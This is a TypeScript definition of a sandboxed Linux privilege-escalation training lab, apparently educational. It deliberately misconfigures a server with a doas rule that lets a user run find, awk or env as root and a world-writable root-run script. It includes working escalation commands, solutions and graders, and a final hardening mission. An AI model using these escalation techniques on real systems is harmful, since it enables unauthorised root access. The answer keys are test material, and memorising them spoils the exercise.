import { localized as t } from '../../i18n/locale';
import type { LabDefinition, LabMission } from '../types';
import type { Random } from '../variation';
import { flag, put } from './helpers';

interface Values { user: string; tool: string; job: string; dir: string; ruleFlag: string; jobFlag: string }

const defaults: Values = { user: 'intern', tool: 'find', job: 'backup.sh', dir: '/opt/jobs', ruleFlag: 'FLAG{1f2e3d4c}', jobFlag: 'FLAG{5b6a7988}' };
const randomValues = (random: Random): Values => ({
  user: random.pick(['intern', 'devops', 'support', 'build']),
  tool: random.pick(['find', 'awk', 'env']),
  job: random.pick(['backup.sh', 'rotate.sh', 'cleanup.sh', 'report.sh']),
  dir: random.pick(['/opt/jobs', '/srv/tasks', '/usr/local/jobs']),
  ruleFlag: flag(random), jobFlag: flag(random),
});

/** How each tool that should never be allowed as root reads a file. */
const abuse: Record<string, (file: string) => string> = {
  find: (file) => `find ${file} -exec cat {} \\;`,
  awk: (file) => `awk 1 ${file}`,
  env: (file) => `env cat ${file}`,
};

function build(v: Values): { nodes: LabDefinition['nodes']; missions: LabMission[] } {
  const script = `${v.dir}/${v.job}`;
  const home = `/home/${v.user}`;
  const as = (command: string) => `su ${v.user} -c '${command.replaceAll("'", "'\\''")}'`;
  const toolPath = v.tool === 'env' ? '/usr/bin/env' : v.tool === 'awk' ? '/usr/bin/awk' : '/usr/bin/find';
  return {
    nodes: [{
      name: 'srv', role: t('Servidor onde você é um usuário comum', 'Server where you are an ordinary user'), ramMb: 128,
      interfaces: [{ network: 'lan', address: '10.0.60.10/24' }],
      setup: [
        `adduser -D ${v.user}`,
        `mkdir -p /etc/doas.d /usr/local/sbin /usr/local/bin ${v.dir} /var/lib/app`,
        put('/etc/doas.conf', `permit nopass ${v.user} as root cmd ${toolPath}\npermit nopass ${v.user} as root cmd /usr/local/bin/restart-app`, '600'),
        put('/usr/local/bin/restart-app', '#!/bin/sh\necho "app restarted"', '755'),
        put('/root/flag.txt', v.ruleFlag, '600'),
        put('/root/job-flag.txt', v.jobFlag, '600'),
        put(script, '#!/bin/sh\ndate > /var/lib/app/last-run', '777'),
        // A scheduled job run by root, visible in the process list.
        put('/usr/local/sbin/scheduler', `#!/bin/sh\nwhile true; do sh ${script}; sleep 4; done`, '755'),
        'setsid /usr/local/sbin/scheduler </dev/null >/dev/null 2>&1 &',
      ],
    }],
    missions: [
      {
        id: 'sudo-rule',
        title: t('A regra generosa demais', 'The rule that is too generous'),
        instructions: t(
          `Vire o usuário comum com \`su - ${v.user}\`. Descubra o que ele pode rodar como root (o \`doas\` é o \`sudo\` daqui) e use isso para ler \`/root/flag.txt\`. Grave a flag em \`${home}/proof-rule.txt\` **como ${v.user}**.`,
          `Become the ordinary user with \`su - ${v.user}\`. Find what it may run as root (\`doas\` is this machine's \`sudo\`) and use it to read \`/root/flag.txt\`. Write the flag to \`${home}/proof-rule.txt\` **as ${v.user}**.`,
        ),
        hints: [
          t('As regras ficam em `/etc/doas.conf`. Aqui ele não é legível, então teste: `doas <comando>` com o caminho completo de ferramentas comuns (`find`, `awk`, `env`).', 'The rules live in `/etc/doas.conf`. It is not readable here, so try `doas <command>` with the full path of common tools (`find`, `awk`, `env`).'),
          t(`A ferramenta liberada é \`${toolPath}\`, e ela sabe ler arquivos ou chamar outros programas.`, `The allowed tool is \`${toolPath}\`, and it can read files or call other programs.`),
        ],
        checks: [{ kind: 'exec', id: 'rule-proof', title: t('Flag lida por escalada', 'Flag read through escalation'), failure: t('A prova precisa conter a flag e pertencer ao usuário comum.', 'The proof must hold the flag and belong to the ordinary user.'), weight: 20, node: 'srv', run: `grep -qF '${v.ruleFlag}' ${home}/proof-rule.txt && [ "$(stat -c %U ${home}/proof-rule.txt)" = ${v.user} ]` }],
        solution: [{ node: 'srv', run: as(`doas /usr/bin/${abuse[v.tool]('/root/flag.txt')} > ${home}/proof-rule.txt`) }],
      },
      {
        id: 'job',
        title: t('A tarefa agendada', 'The scheduled job'),
        instructions: t(
          `Algo roda como root de tempos em tempos. Descubra o quê, aproveite para copiar \`/root/job-flag.txt\` e grave a flag em \`${home}/proof-job.txt\` como **${v.user}**.`,
          `Something runs as root every few seconds. Find out what, use it to get \`/root/job-flag.txt\` and write the flag to \`${home}/proof-job.txt\` as **${v.user}**.`,
        ),
        hints: [
          t('`ps` mostra um agendador; leia o script dele e confira as permissões do que ele executa com `ls -l`.', '`ps` shows a scheduler; read its script and check the permissions of what it runs with `ls -l`.'),
          t('Se você pode escrever num script que o root executa, pode pedir ao root que copie o arquivo para um lugar legível.', 'If you can write to a script that root runs, you can ask root to copy the file somewhere readable.'),
        ],
        checks: [{ kind: 'exec', id: 'job-proof', title: t('Flag obtida pela tarefa', 'Flag taken through the job'), failure: t('A prova precisa conter a flag e pertencer ao usuário comum.', 'The proof must hold the flag and belong to the ordinary user.'), weight: 20, node: 'srv', run: `grep -qF '${v.jobFlag}' ${home}/proof-job.txt && [ "$(stat -c %U ${home}/proof-job.txt)" = ${v.user} ]` }],
        solution: [{ node: 'srv', run: `${as(`echo "cp /root/job-flag.txt /tmp/loot; chmod 644 /tmp/loot" >> ${script}`)} && sleep 9 && ${as(`cat /tmp/loot > ${home}/proof-job.txt`)}` }],
      },
      {
        id: 'harden',
        title: t('Feche os dois caminhos', 'Close both paths'),
        instructions: t(
          `Como root: retire a permissão perigosa do \`doas\` (o usuário ainda deve poder rodar \`/usr/local/bin/restart-app\`), e deixe a tarefa agendada funcionando, mas sem que o usuário possa alterá-la. Apague o que você plantou no script.`,
          `As root: remove the dangerous \`doas\` permission (the user must still be able to run \`/usr/local/bin/restart-app\`), and keep the scheduled job working without letting the user change it. Remove what you planted in the script.`,
        ),
        hints: [t('Edite `/etc/doas.conf` e use `chmod 755` no script.', 'Edit `/etc/doas.conf` and use `chmod 755` on the script.')],
        checks: [
          { kind: 'exec', id: 'rule-closed', title: t('Regra restrita ao necessário', 'Rule limited to what is needed'), failure: t('A ferramenta ainda roda como root, ou o restart-app deixou de funcionar.', 'The tool still runs as root, or restart-app stopped working.'), weight: 30, node: 'srv', run: `${as('doas /usr/local/bin/restart-app')} | grep -q restarted && ! ${as(`doas /usr/bin/${abuse[v.tool]('/root/flag.txt')}`)} 2>/dev/null | grep -q FLAG` },
          { kind: 'exec', id: 'job-closed', title: t('Tarefa protegida e ativa', 'Job protected and running'), failure: t('O usuário ainda escreve no script, há resto do ataque ou a tarefa parou.', 'The user can still write the script, the planted line remains or the job stopped.'), weight: 30, node: 'srv', run: `! ${as(`test -w ${script}`)} && ! grep -q job-flag ${script} && rm -f /var/lib/app/last-run && sleep 9 && test -s /var/lib/app/last-run` },
        ],
        solution: [{ node: 'srv', run: `sed -i '/cmd \\/usr\\/bin\\//d' /etc/doas.conf && sed -i '/job-flag/d' ${script} && chmod 755 ${script}` }],
      },
    ],
  };
}

export const linuxPrivesc: LabDefinition = {
  slug: 'linux-privesc',
  version: 1,
  category: 'offensive',
  difficulty: 'intermediate',
  minutes: 45,
  driver: 'wasm',
  title: t('Escalada de privilégio no Linux', 'Linux privilege escalation'),
  summary: t('De usuário comum a root por duas falhas de configuração; depois, corrija as duas. Só nesta máquina de laboratório.', 'From ordinary user to root through two misconfigurations; then fix both. Only on this lab machine.'),
  objectives: [
    t('Enumerar permissões e tarefas do sistema', 'Enumerate permissions and scheduled jobs'),
    t('Abusar de uma regra de elevação e de um script gravável', 'Abuse an elevation rule and a writable script'),
    t('Aplicar o menor privilégio sem quebrar o que funciona', 'Apply least privilege without breaking what works'),
  ],
  prerequisites: [t('Usuários e permissões no Linux', 'Users and permissions in Linux')],
  skills: ['offensive-security', 'pentest-methodology', 'secure-engineering'],
  networks: [{ id: 'lan', cidr: '10.0.60.0/24' }],
  ...build(defaults),
  vary: (random) => build(randomValues(random)),
};
